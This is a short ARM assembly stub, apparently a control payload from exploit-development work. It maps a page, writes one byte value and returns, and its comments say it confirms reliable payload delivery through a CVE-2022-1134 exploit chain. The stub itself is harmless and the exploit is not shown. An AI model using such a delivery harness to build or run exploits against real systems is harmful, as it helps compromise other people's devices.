.arm
.syntax unified
.global _start
@ p1: MINIMAL RETURNING control. Single thread, no clone, no futex.
@   Write 0x41 to data+0x18, return normally. Validates exploit delivery:
@   if out shows 18=65 reliably, the CVE-2022-1134 chain is solid and any
@   death in another probe is a real effect, not exploit flakiness.
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r3, #0x41
    str r3, [r11, #0x18]
    mov r0, r11
out:
    pop {r4-r11, pc}
